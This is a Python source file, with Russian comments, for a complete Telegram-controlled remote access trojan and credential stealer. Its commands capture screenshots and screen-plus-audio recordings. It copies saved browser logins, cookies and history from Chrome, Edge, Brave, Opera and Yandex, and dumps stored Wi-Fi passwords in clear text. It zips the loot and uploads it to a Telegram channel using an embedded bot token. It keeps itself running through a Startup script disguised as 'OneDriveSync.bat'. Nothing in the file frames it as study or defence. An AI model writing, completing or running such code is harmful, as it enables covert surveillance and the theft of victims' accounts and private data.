import os
import time
import io
import sys
import shutil
import wave
import glob
import re
import zipfile
import socket
import platform
import threading
import subprocess
import requests
import numpy as np
import mss
import imageio
import imageio_ffmpeg
import psutil
from PIL import ImageGrab

# ================= НАСТРОЙКИ =================
BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHANNEL_ID = "-1004391078050"
ALLOWED_USER = None   # None = любой; или свой user_id для ограничения
# ============================================

API = f"https://api.telegram.org/bot{BOT_TOKEN}"
_recording_lock = threading.Lock()

# ================= TELEGRAM =================

def send_screenshot(img_bytes, caption="📸 Скриншот ПК"):
    boundary = "----TiffanyBoundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="chat_id"\r\n\r\n{CHANNEL_ID}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="photo"; filename="screen.jpg"\r\n'
        f"Content-Type: image/jpeg\r\n\r\n"
    ).encode() + img_bytes + f"\r\n--{boundary}--\r\n".encode()
    try:
        r = requests.post(
            f"{API}/sendPhoto",
            data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            timeout=20,
        )
        return r.status_code == 200
    except Exception:
        return False

def send_video(path, caption="🎥 Запись экрана (30 сек)"):
    try:
        with open(path, "rb") as f:
            files = {"video": ("record.mp4", f, "video/mp4")}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendVideo", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception as e:
        print("❌ Ошибка отправки видео:", e)
        return False

def send_document(path, caption="📦 Данные с ПК"):
    try:
        with open(path, "rb") as f:
            files = {"document": (os.path.basename(path), f)}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendDocument", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception as e:
        print("❌ Ошибка отправки документа:", e)
        return False

# ================= СКРИНШОТ =================

def take_screenshot():
    try:
        img = ImageGrab.grab(all_screens=True)
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return buf.getvalue()
    except Exception:
        return None

# ================= /gs (ВИДЕО + ЗВУК + ВСЕ МОНИТОРЫ) =================

def grab_all_monitors(sct):
    monitors = sct.monitors[1:]
    shots = []
    for m in monitors:
        s = sct.grab(m)
        arr = np.array(s)[:, :, :3][:, :, ::-1]
        shots.append(arr)
    if len(shots) == 1:
        return shots[0]
    h = max(a.shape[0] for a in shots)
    padded = []
    for a in shots:
        if a.shape[0] < h:
            pad = np.zeros((h - a.shape[0], a.shape[1], 3), dtype=a.dtype)
            a = np.vstack([a, pad])
        padded.append(a)
    return np.hstack(padded)

def record_audio_to_wav(path, duration):
    try:
        import pyaudiowpatch as pyaudio
    except Exception:
        return False
    p = pyaudio.PyAudio()
    try:
        wasapi = p.get_host_api_info_by_type(pyaudio.paWASAPI)
        default_speakers = p.get_device_info_by_index(wasapi["defaultOutputDevice"])
        if not default_speakers.get("isLoopbackDevice"):
            for i in range(p.get_device_count()):
                info = p.get_device_info_by_index(i)
                if info.get("isLoopbackDevice") and info.get("name", "").startswith(
                    default_speakers.get("name", "")[:20]
                ):
                    default_speakers = info
                    break
        rate = int(default_speakers["defaultSampleRate"])
        ch = int(default_speakers["maxInputChannels"]) or 2
        fpb = 1024
        stream = p.open(
            format=pyaudio.paInt16,
            channels=ch,
            rate=rate,
            frames_per_buffer=fpb,
            input=True,
            input_device_index=int(default_speakers["index"]),
        )
        end = time.time() + duration
        with wave.open(path, "wb") as wf:
            wf.setnchannels(ch)
            wf.setsampwidth(2)
            wf.setframerate(rate)
            while time.time() < end:
                try:
                    data = stream.read(fpb, exception_on_overflow=False)
                    wf.writeframes(data)
                except Exception:
                    break
        stream.stop_stream()
        stream.close()
        return True
    except Exception as e:
        print("❌ Ошибка записи звука:", e)
        return False
    finally:
        p.terminate()

def record_screen(duration=30, fps=10):
    if not _recording_lock.acquire(blocking=False):
        return False
    try:
        tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanyRec")
        shutil.rmtree(tmp_dir, ignore_errors=True)
        os.makedirs(tmp_dir, exist_ok=True)
        ts = int(time.time())
        video_raw = os.path.join(tmp_dir, f"video_raw_{ts}.mp4")
        video_final = os.path.join(tmp_dir, f"video_final_{ts}.mp4")
        audio_wav = os.path.join(tmp_dir, f"audio_{ts}.wav")

        audio_ok = [False]
        def audio_worker():
            audio_ok[0] = record_audio_to_wav(audio_wav, duration)

        t_audio = threading.Thread(target=audio_worker, daemon=True)
        t_audio.start()

        writer = None
        frames_sent = 0
        try:
            with mss.mss() as sct:
                frame_time = 1.0 / fps
                end = time.time() + duration
                while time.time() < end:
                    t0 = time.time()
                    frame = grab_all_monitors(sct)
                    if writer is None:
                        writer = imageio.get_writer(
                            video_raw,
                            fps=fps,
                            codec="libx264",
                            macro_block_size=16,
                            output_params=["-pix_fmt", "yuv420p", "-preset", "veryfast", "-crf", "26"],
                        )
                    writer.append_data(frame)
                    frames_sent += 1
                    elapsed = time.time() - t0
                    if elapsed < frame_time:
                        time.sleep(frame_time - elapsed)
        except Exception as e:
            print("❌ Ошибка записи видео:", e)
        finally:
            if writer is not None:
                try:
                    writer.close()
                except Exception:
                    pass

        t_audio.join(timeout=duration + 5)

        final_path = video_raw
        try:
            ffmpeg = imageio_ffmpeg.get_ffmpeg_exe()
            if audio_ok[0] and os.path.exists(audio_wav) and frames_sent > 0:
                cmd = [
                    ffmpeg, "-y",
                    "-i", video_raw,
                    "-i", audio_wav,
                    "-c:v", "copy",
                    "-c:a", "aac",
                    "-b:a", "128k",
                    "-shortest",
                    video_final,
                ]
                subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=60)
                if os.path.exists(video_final) and os.path.getsize(video_final) > 0:
                    final_path = video_final
        except Exception as e:
            print("❌ Ошибка мультиплекса:", e)

        ok = False
        if frames_sent > 0 and os.path.exists(final_path):
            ok = send_video(final_path)

        shutil.rmtree(tmp_dir, ignore_errors=True)
        return ok
    finally:
        _recording_lock.release()

# ================= /steal =================

def copy_if_exists(src, dst):
    try:
        if os.path.exists(src):
            shutil.copy2(src, dst)
            return True
    except Exception:
        pass
    return False

def collect_browser_data(out_dir):
    local_appdata = os.environ.get("LOCALAPPDATA", "")
    appdata = os.environ.get("APPDATA", "")
    chromium_paths = {
        "Chrome": os.path.join(local_appdata, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(local_appdata, "Microsoft", "Edge", "User Data"),
        "Brave": os.path.join(local_appdata, "BraveSoftware", "Brave-Browser", "User Data"),
        "Opera": os.path.join(appdata, "Opera Software", "Opera Stable"),
        "Yandex": os.path.join(local_appdata, "Yandex", "YandexBrowser", "User Data"),
    }
    for name, base in chromium_paths.items():
        if not os.path.isdir(base):
            continue
        browser_out = os.path.join(out_dir, "browsers", name)
        os.makedirs(browser_out, exist_ok=True)
        copy_if_exists(os.path.join(base, "Local State"), os.path.join(browser_out, "Local State"))
        profile_dirs = []
        for p in glob.glob(os.path.join(base, "Default")) + glob.glob(os.path.join(base, "Profile *")):
            if os.path.isdir(p):
                profile_dirs.append(p)
        for pdir in profile_dirs:
            prof_name = os.path.basename(pdir)
            prof_out = os.path.join(browser_out, prof_name)
            os.makedirs(prof_out, exist_ok=True)
            for fname in ("Login Data", "Cookies", "History", "Web Data", "Bookmarks"):
                copy_if_exists(os.path.join(pdir, fname), os.path.join(prof_out, fname))
            copy_if_exists(os.path.join(pdir, "Network", "Cookies"),
                           os.path.join(prof_out, "Network_Cookies"))

def collect_wifi_passwords():
    lines = []
    try:
        out = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"], text=True, errors="ignore"
        )
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
        for prof in profiles:
            prof = prof.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", f"name={prof}", "key=clear"],
                    text=True, errors="ignore",
                )
                key_m = re.search(r"Key Content\s*:\s*(.+)", detail)
                key = key_m.group(1).strip() if key_m else "(нет/недоступно)"
                lines.append(f"{prof} : {key}")
            except Exception:
                lines.append(f"{prof} : (ошибка)")
    except Exception:
        pass
    return "\n".join(lines)

def collect_system_info():
    info = []
    try:
        info.append(f"User: {os.environ.get('USERNAME', '?')}")
        info.append(f"Computer: {socket.gethostname()}")
        info.append(f"OS: {platform.platform()}")
        info.append(f"CPU: {platform.processor()}")
        try:
            info.append(f"RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB")
        except Exception:
            pass
        try:
            info.append(f"LAN IP: {socket.gethostbyname(socket.gethostname())}")
        except Exception:
            pass
    except Exception:
        pass
    return "\n".join(info)

def collect_desktop_and_downloads():
    lines = []
    for folder in (os.path.join(os.path.expanduser("~"), "Desktop"),
                   os.path.join(os.path.expanduser("~"), "Downloads")):
        if os.path.isdir(folder):
            lines.append(f"=== {folder} ===")
            try:
                for f in os.listdir(folder):
                    p = os.path.join(folder, f)
                    try:
                        sz = os.path.getsize(p) if os.path.isfile(p) else 0
                        lines.append(f"{f}  ({sz} bytes)")
                    except Exception:
                        lines.append(f)
            except Exception:
                pass
    return "\n".join(lines)

def do_steal():
    tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanySteal")
    shutil.rmtree(tmp_dir, ignore_errors=True)
    os.makedirs(tmp_dir, exist_ok=True)
    try:
        with open(os.path.join(tmp_dir, "system_info.txt"), "w", encoding="utf-8") as f:
            f.write(collect_system_info())
        with open(os.path.join(tmp_dir, "wifi.txt"), "w", encoding="utf-8") as f:
            f.write(collect_wifi_passwords())
        with open(os.path.join(tmp_dir, "desktop_downloads.txt"), "w", encoding="utf-8") as f:
            f.write(collect_desktop_and_downloads())
        collect_browser_data(tmp_dir)

        zip_path = os.path.join(tmp_dir, f"steal_{int(time.time())}.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
            for root, _, files in os.walk(tmp_dir):
                for fn in files:
                    if fn == os.path.basename(zip_path):
                        continue
                    full = os.path.join(root, fn)
                    arc = os.path.relpath(full, tmp_dir)
                    z.write(full, arc)

        send_document(zip_path)
    except Exception as e:
        print("❌ Ошибка стиллера:", e)
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

# ================= КОМАНДЫ =================

def handle_command(text):
    t = text.strip().lower()
    if t.startswith("/screen"):
        data = take_screenshot()
        if data:
            send_screenshot(data)
    elif t.startswith("/gs"):
        threading.Thread(target=record_screen, args=(30, 10), daemon=True).start()
    elif t.startswith("/steal"):
        threading.Thread(target=do_steal, daemon=True).start()

# ================= POLLING =================

def get_updates(offset=None):
    params = {"timeout": 25}
    if offset is not None:
        params["offset"] = offset
    try:
        r = requests.get(f"{API}/getUpdates", params=params, timeout=35)
        if r.status_code == 200:
            return r.json().get("result", [])
    except Exception:
        pass
    return []

def poll_loop():
    offset = None
    while True:
        updates = get_updates(offset)
        for upd in updates:
            offset = upd["update_id"] + 1
            msg = upd.get("message") or upd.get("channel_post") or {}
            text = msg.get("text", "")
            user = msg.get("from", {}).get("id")
            if ALLOWED_USER and user != ALLOWED_USER:
                continue
            if text:
                handle_command(text)
        time.sleep(1)

# ================= АВТОЗАПУСК =================

def add_to_startup():
    if not getattr(sys, "frozen", False):
        return
    startup = os.path.join(
        os.environ.get("APPDATA", ""),
        "Microsoft", "Windows", "Start Menu", "Programs", "Startup"
    )
    os.makedirs(startup, exist_ok=True)
    bat = os.path.join(startup, "OneDriveSync.bat")
    exe = sys.executable
    try:
        with open(bat, "w") as f:
            f.write(f'@echo off\nstart "" "{exe}"\n')
    except Exception:
        pass

def main():
    add_to_startup()
    poll_loop()

if __name__ == "__main__":
    main()
